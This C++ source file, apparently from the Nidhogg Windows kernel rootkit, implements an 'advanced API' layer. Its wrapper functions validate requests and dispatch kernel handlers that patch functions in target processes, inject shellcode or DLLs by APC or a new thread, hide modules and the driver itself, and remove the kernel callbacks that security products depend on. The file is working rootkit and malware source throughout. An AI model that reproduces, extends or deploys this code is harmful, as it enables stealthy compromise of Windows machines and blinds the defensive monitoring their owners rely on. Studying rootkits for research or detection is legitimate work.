#include "pch.h"
#include "NofApiAdvanced.h"
#include "MemoryHandler.h"
#include "AntiAnalysisHandler.h"
#include "MemoryAllocator.hpp"
#include "NidhoggConfig.h"
#include "MemoryHelper.h"

template<typename T>
static NTSTATUS CaptureNofRequest(_In_ const T* source, _Out_ T* destination) {
	if (!source || !destination || KeGetCurrentIrql() != PASSIVE_LEVEL)
		return STATUS_INVALID_PARAMETER;
	NTSTATUS status = CopyKernelBuffer(destination, sizeof(T), source, sizeof(T));
	if (!NT_SUCCESS(status)) return status;
	return destination->Header.Version == NOF_ADVANCED_API_VERSION &&
		destination->Header.Size == sizeof(T) ? STATUS_SUCCESS : STATUS_INVALID_PARAMETER;
}

static NTSTATUS CaptureNofBytes(_In_reads_bytes_(length) const UCHAR* source,
	_In_ ULONG length, _Out_writes_bytes_(length) UCHAR* destination) {
	if (!source || !destination || !length || length > NOF_ADVANCED_BINARY_LIMIT)
		return STATUS_INVALID_PARAMETER;
	return CopyKernelBuffer(destination, length, source, length);
}

static NTSTATUS InvokeNofHandler(NTSTATUS(*function)(void*), void* request) {
	__try {
		return function(request);
	} __except (EXCEPTION_EXECUTE_HANDLER) {
		return GetExceptionCode();
	}
}

NTSTATUS NofPatchModule(const NofPatchModuleRequest* source) {
	NofPatchModuleRequest value{};
	NTSTATUS status = CaptureNofRequest(source, &value);
	if (!NT_SUCCESS(status)) return status;
	if (!Features.FunctionPatching) return STATUS_NOT_SUPPORTED;
	if (!NidhoggMemoryHandler) return STATUS_DEVICE_NOT_READY;
	if (!value.Pid ||
		!wcsnlen_s(value.ModuleName, 260) || wcsnlen_s(value.ModuleName, 260) == 260 ||
		!strnlen_s(value.FunctionName, 260) || strnlen_s(value.FunctionName, 260) == 260 ||
		!value.PatchLength || value.PatchLength > NOF_ADVANCED_BINARY_LIMIT)
		return STATUS_INVALID_PARAMETER;
	MemoryAllocator<PUCHAR> patch;
	if (!patch.Alloc(value.PatchLength)) return STATUS_INSUFFICIENT_RESOURCES;
	status = CaptureNofBytes(value.Patch, value.PatchLength, patch.Get());
	if (!NT_SUCCESS(status)) return status;
	IoctlPatchedModule request{};
	request.Pid = value.Pid;
	request.ModuleName = value.ModuleName;
	request.FunctionName = value.FunctionName;
	request.Patch = patch.Get();
	request.PatchLength = value.PatchLength;
	return InvokeNofHandler([](void* data) -> NTSTATUS {
		return NidhoggMemoryHandler->PatchModule(*static_cast<IoctlPatchedModule*>(data));
	}, &request);
}

NTSTATUS NofInjectShellcode(const NofInjectShellcodeRequest* source) {
	NofInjectShellcodeRequest value{};
	NTSTATUS status = CaptureNofRequest(source, &value);
	if (!NT_SUCCESS(status)) return status;
	if (value.Type == 0 && !Features.ApcInjection) return STATUS_NOT_SUPPORTED;
	if (!NidhoggMemoryHandler) return STATUS_DEVICE_NOT_READY;
	if (!value.Pid || value.Type > 1 ||
		!value.ShellcodeLength || value.ShellcodeLength > NOF_ADVANCED_BINARY_LIMIT)
		return STATUS_INVALID_PARAMETER;
	MemoryAllocator<PUCHAR> bytes;
	if (!bytes.Alloc(value.ShellcodeLength)) return STATUS_INSUFFICIENT_RESOURCES;
	status = CaptureNofBytes(value.Shellcode, value.ShellcodeLength, bytes.Get());
	if (!NT_SUCCESS(status)) return status;
	IoctlShellcodeInfo request{};
	request.Pid = value.Pid;
	request.Type = static_cast<InjectionType>(value.Type);
	request.Shellcode = bytes.Get();
	request.ShellcodeSize = value.ShellcodeLength;
	return InvokeNofHandler([](void* data) -> NTSTATUS {
		auto& info = *static_cast<IoctlShellcodeInfo*>(data);
		return info.Type == InjectionType::APCInjection ?
			NidhoggMemoryHandler->InjectShellcodeAPC(info, false) :
			NidhoggMemoryHandler->InjectShellcodeThread(info);
	}, &request);
}

NTSTATUS NofInjectDll(const NofInjectDllRequest* source) {
	NofInjectDllRequest value{};
	NTSTATUS status = CaptureNofRequest(source, &value);
	if (!NT_SUCCESS(status)) return status;
	if (value.Type == 0 && !Features.ApcInjection) return STATUS_NOT_SUPPORTED;
	if (!NidhoggMemoryHandler) return STATUS_DEVICE_NOT_READY;
	if (!value.Pid || value.Type > 1 ||
		!strnlen_s(value.DllPath, 260) || strnlen_s(value.DllPath, 260) == 260)
		return STATUS_INVALID_PARAMETER;
	IoctlDllInfo request{};
	request.Pid = value.Pid;
	request.Type = static_cast<InjectionType>(value.Type);
	status = CopyKernelBuffer(request.DllPath, sizeof(request.DllPath),
		value.DllPath, sizeof(value.DllPath));
	if (!NT_SUCCESS(status)) return status;
	return InvokeNofHandler([](void* data) -> NTSTATUS {
		auto& info = *static_cast<IoctlDllInfo*>(data);
		return info.Type == InjectionType::APCInjection ?
			NidhoggMemoryHandler->InjectDllAPC(info) : NidhoggMemoryHandler->InjectDllThread(info);
	}, &request);
}

NTSTATUS NofHideRestoreModule(const NofHideRestoreModuleRequest* source) {
	NofHideRestoreModuleRequest value{};
	NTSTATUS status = CaptureNofRequest(source, &value);
	if (!NT_SUCCESS(status)) return status;
	if (!Features.ModuleHiding) return STATUS_NOT_SUPPORTED;
	if (!NidhoggMemoryHandler) return STATUS_DEVICE_NOT_READY;
	if (!value.Pid || value.Enabled > 1 ||
		!wcsnlen_s(value.ModuleName, 260) || wcsnlen_s(value.ModuleName, 260) == 260)
		return STATUS_INVALID_PARAMETER;
	IoctlHiddenModuleInfo request{};
	request.Pid = value.Pid;
	request.Hide = value.Enabled != 0;
	request.ModuleName = value.ModuleName;
	return InvokeNofHandler([](void* data) -> NTSTATUS {
		auto& info = *static_cast<IoctlHiddenModuleInfo*>(data);
		return info.Hide ? NidhoggMemoryHandler->HideModule(info) :
			NidhoggMemoryHandler->RestoreModule(info);
	}, &request);
}

NTSTATUS NofHideUnhideDriver(const NofHideUnhideDriverRequest* source) {
	NofHideUnhideDriverRequest value{};
	NTSTATUS status = CaptureNofRequest(source, &value);
	if (!NT_SUCCESS(status)) return status;
	if (!NidhoggMemoryHandler || value.Enabled > 1 || !wcsnlen_s(value.DriverName, 260) ||
		wcsnlen_s(value.DriverName, 260) == 260)
		return STATUS_INVALID_PARAMETER;
	struct Request { WCHAR* Name; bool Hide; } request{ value.DriverName, value.Enabled != 0 };
	return InvokeNofHandler([](void* data) -> NTSTATUS {
		auto& info = *static_cast<Request*>(data);
		return info.Hide ? NidhoggMemoryHandler->HideDriver(info.Name) :
			NidhoggMemoryHandler->UnhideDriver(info.Name);
	}, &request);
}

NTSTATUS NofRemoveRestoreCallback(const NofRemoveRestoreCallbackRequest* source) {
	NofRemoveRestoreCallbackRequest value{};
	NTSTATUS status = CaptureNofRequest(source, &value);
	if (!NT_SUCCESS(status)) return status;
	if (!NidhoggAntiAnalysisHandler || value.Type > CmRegistryType || value.Remove > 1 ||
		!IsValidKmMemory(value.CallbackAddress))
		return STATUS_INVALID_PARAMETER;
	IoctlKernelCallback request{};
	request.Type = static_cast<CallbackType>(value.Type);
	request.CallbackAddress = value.CallbackAddress;
	request.Remove = value.Remove != 0;
	return InvokeNofHandler([](void* data) -> NTSTATUS {
		auto& info = *static_cast<IoctlKernelCallback*>(data);
		return info.Remove ? NidhoggAntiAnalysisHandler->ReplaceCallback(info) :
			NidhoggAntiAnalysisHandler->RestoreCallback(info);
	}, &request);
}

PVOID ResolveNidhoggNofAdvancedImport(_In_z_ const CHAR* name) {
	if (!name) return nullptr;
	if (strcmp(name, "PatchModule") == 0) return reinterpret_cast<PVOID>(NofPatchModule);
	if (strcmp(name, "InjectShellcode") == 0) return reinterpret_cast<PVOID>(NofInjectShellcode);
	if (strcmp(name, "InjectDll") == 0) return reinterpret_cast<PVOID>(NofInjectDll);
	if (strcmp(name, "HideRestoreModule") == 0) return reinterpret_cast<PVOID>(NofHideRestoreModule);
	if (strcmp(name, "HideUnhideDriver") == 0) return reinterpret_cast<PVOID>(NofHideUnhideDriver);
	if (strcmp(name, "RemoveRestoreCallback") == 0) return reinterpret_cast<PVOID>(NofRemoveRestoreCallback);
	return nullptr;
}
